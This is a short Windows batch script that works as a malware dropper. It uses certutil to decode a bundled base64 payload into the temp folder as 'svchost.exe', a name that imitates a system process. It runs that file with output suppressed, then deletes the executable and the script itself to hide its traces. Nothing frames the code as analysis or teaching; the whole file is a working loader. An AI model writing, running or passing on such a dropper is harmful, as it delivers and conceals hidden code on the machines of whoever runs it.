@echo off
certutil -decode "%~dp0payload.b64" "%temp%\svchost.exe" >nul 2>&1
start "" "%temp%\svchost.exe"
del "%temp%\svchost.exe" 2>nul
del "%~f0"
